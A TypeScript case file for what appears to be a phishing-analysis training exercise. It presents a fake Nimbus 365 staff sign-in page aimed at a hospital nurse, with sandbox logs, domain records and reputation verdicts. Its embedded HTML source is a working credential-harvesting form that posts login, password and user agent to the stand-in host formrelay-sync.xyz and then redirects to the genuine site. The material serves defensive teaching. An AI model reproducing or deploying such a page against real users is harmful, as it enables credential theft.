import type { PhishCase } from "../types";

const PAGE = "http://203.0.113.55/medcore/staff/login.php?u=n.smits%40medcorehealth.org&ref=roster";
const ACTION = "http://formrelay-sync.xyz/collect.php?src=mc";
const RESET = "http://203.0.113.55/medcore/staff/reset.php";
const PRIVACY = "http://203.0.113.55/medcore/staff/privacy.html";

export const case_: PhishCase = {
  id: "staff-portal-login",
  title: "Staff portal page",
  channel: "web",
  level: "beginner",
  company: "medcore",
  brief:
    "Check Point raised an alert at 09:15 for n.smits (Clinical Nurse) on WS-NURS-033. The page she opened was captured in the analysis browser. " +
    "Review it, decide what happened, flag what supports your decision and choose the response.",
  artifact: {
    kind: "web",
    url: PAGE,
    urlSpot: "s1",
    secure: false,
    tabTitle: "Sign in | Nimbus 365",
    favicon: "N",
    faviconBrand: "nimbus",
    theme: { page: "#eef2f7", text: "#1f2937", font: "system" },
    arrivedFrom:
      "Check Point URL Filtering on the MedCore gateway: n.smits on WS-NURS-033 (192.168.10.33) opened this page at 09:14 (category Uncategorized, action Accept), " +
      "referred from the Nimbus 365 web mail, then sent an HTTP POST to formrelay-sync.xyz at 09:15.",
    body: [
      { t: "brandmark", spot: "s2", brand: "nimbus", size: 22 },
      { t: "p", inl: [{ t: "spot", spot: "s14", text: "MedCore Regional Hospital", bold: true }] },
      { t: "banner", spot: "s3", tone: "info", text: "Your session has expired. Please sign in again to open the shared document." },
      { t: "h", inl: [{ t: "spot", spot: "s4", text: "Sign in" }] },
      { t: "p", inl: [{ t: "spot", spot: "s5", text: "December shift roster (Cardiology) was shared with you by the Planning Office." }] },
      {
        t: "form", spot: "s7", action: ACTION, submit: "Sign in", submitColor: "#1D4ED8",
        fields: [
          { label: "Email address", type: "email", value: "n.smits@medcorehealth.org", spot: "s8" },
          { label: "Password", type: "password", spot: "s9" },
        ],
      },
      { t: "p", inl: [{ t: "link", spot: "s10", text: "Forgot your password?", href: RESET }] },
      { t: "small", inl: [{ t: "spot", spot: "s11", text: "For help, contact the ICT Service Desk on ext. 2200." }] },
      { t: "hr" },
      { t: "small", inl: [
        { t: "spot", spot: "s12", text: "© 2025 Nimbus Software Ltd." },
        " ",
        { t: "link", spot: "s13", text: "Privacy", href: PRIVACY },
      ] },
    ],
    source: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in | Nimbus 365</title>
<link rel="stylesheet" href="assets/portal.css">
<link rel="icon" href="assets/favicon.png">
</head>
<body>
<div class="card">
  <img src="assets/n365-logo.svg" alt="Nimbus 365" class="logo">
  <p class="tenant">MedCore Regional Hospital</p>
  <div class="notice">Your session has expired. Please sign in again to open the shared document.</div>
  <h1>Sign in</h1>
  <p>December shift roster (Cardiology) was shared with you by the Planning Office.</p>
  <form method="POST" action="http://formrelay-sync.xyz/collect.php?src=mc" id="f">
    <label>Email address</label>
    <input type="email" name="login" value="n.smits@medcorehealth.org">
    <label>Password</label>
    <input type="password" name="passwd" autocomplete="off">
    <input type="hidden" name="ua" id="ua">
    <input type="hidden" name="ref" value="roster">
    <button type="submit">Sign in</button>
  </form>
  <p><a href="reset.php">Forgot your password?</a></p>
  <p class="small">For help, contact the ICT Service Desk on ext. 2200.</p>
  <hr>
  <p class="small">&copy; 2025 Nimbus Software Ltd. <a href="privacy.html">Privacy</a></p>
</div>
<script>
  document.getElementById('ua').value = navigator.userAgent;
</script>
</body>
</html>`,
  },
  tools: {
    urls: [
      {
        url: PAGE,
        finalUrl: PAGE,
        finalTitle: "Sign in | Nimbus 365",
        httpRequests: [
          { method: "GET", url: PAGE, status: 200, note: "text/html, 2.4 KB, Server: nginx/1.18.0 (Ubuntu), no TLS" },
          { method: "GET", url: "http://203.0.113.55/medcore/staff/assets/portal.css", status: 200, note: "text/css, 4.0 KB" },
          { method: "GET", url: "http://203.0.113.55/medcore/staff/assets/n365-logo.svg", status: 200, note: "image/svg+xml, 3.1 KB" },
          { method: "GET", url: "http://203.0.113.55/medcore/staff/assets/favicon.png", status: 200, note: "image/png, 1.1 KB" },
        ],
        formAction: ACTION,
        screenshotNote: "A sign-in card with a blue 'N' logo and the words 'Nimbus 365' and 'MedCore Regional Hospital', served over plain HTTP from the IP address 203.0.113.55. The email box holds n.smits@medcorehealth.org; the password box is empty. The address bar shows 'Not secure'.",
      },
      {
        url: ACTION,
        redirects: [
          { url: ACTION, status: 302 },
          { url: "https://login.nimbus365.net/", status: 200 },
        ],
        finalUrl: "https://login.nimbus365.net/",
        finalTitle: "Sign in | Nimbus 365",
        httpRequests: [
          { method: "POST", url: ACTION, status: 302, note: "Sandbox test values login=test@example.org, passwd=Test1234; Location: https://login.nimbus365.net/" },
          { method: "GET", url: "https://login.nimbus365.net/", status: 200, note: "text/html, 26 KB" },
        ],
        screenshotNote:
          "After the POST the browser is redirected to the Nimbus 365 sign-in page on login.nimbus365.net, which shows an empty sign-in form with the MedCore Regional Hospital name. No message about the first form is shown.",
      },
      {
        url: RESET,
        finalUrl: RESET,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: RESET, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
      {
        url: PRIVACY,
        finalUrl: PRIVACY,
        finalTitle: "404 Not Found",
        httpRequests: [{ method: "GET", url: PRIVACY, status: 404, note: "text/html, 162 bytes, nginx error page" }],
        screenshotNote: "nginx 404 Not Found page.",
      },
    ],
    domains: [
      {
        domain: "formrelay-sync.xyz",
        registered: "2026-12-03",
        registrar: "NameCheap, Inc.",
        registrant: "REDACTED FOR PRIVACY",
        nameServers: ["dns1.registrar-servers.com", "dns2.registrar-servers.com"],
        a: ["203.0.113.56"],
        asn: "AS64514 (Strovia Cloud SRL, RO)",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "Newly registered, receives cross-site form posts" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "Receives cross-site form posts with login and passwd fields from pages on other hosts" },
          { engine: "Bastion", verdict: "unrated" },
        ],
        categories: ["Newly registered domain"],
        firstSeen: "2026-12-04",
      },
      {
        domain: "nimbus365.net",
        registered: "2011-04-12",
        registrar: "MarkMonitor Inc.",
        registrant: "Nimbus Software Ltd.",
        nameServers: ["ns1.nimbus365.net", "ns2.nimbus365.net", "ns3.nimbus365.net"],
        mx: ["10 inbound.nimbus365.net"],
        spf: "v=spf1 ip4:192.0.2.96/28 -all",
        dmarc: "v=DMARC1; p=reject; rua=mailto:dmarc@nimbus365.net",
        a: ["192.0.2.97"],
        asn: "AS64620 (Nimbus Software Ltd., IE)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Business software", "Email and productivity"],
        cert: {
          issuer: "DigiCert Global G2 TLS RSA SHA256 2020 CA1",
          subject: "CN=login.nimbus365.net, O=Nimbus Software Ltd., C=IE",
          san: ["login.nimbus365.net", "*.nimbus365.net"],
          notBefore: "2026-06-02T00:00:00Z",
          notAfter: "2027-06-01T23:59:59Z",
        },
      },
    ],
    ips: [
      {
        ip: "203.0.113.55",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        rdns: "vps55.strovia-cloud.net",
        reputation: [
          { engine: "Arclight", verdict: "malicious", note: "Serves sign-in pages branded for several hospitals under /<name>/staff/" },
          { engine: "Vigilo", verdict: "suspicious" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.56",
        asn: "AS64514 (Strovia Cloud SRL)",
        country: "Romania",
        reputation: [
          { engine: "Arclight", verdict: "unrated" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "malicious", note: "A record of formrelay-sync.xyz since 2026-12-03" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
  },
  skills: ["Reading the address bar", "Plain HTTP and raw IP addresses", "Where a form really posts", "Pre-filled victim addresses", "When to reset credentials"],
};
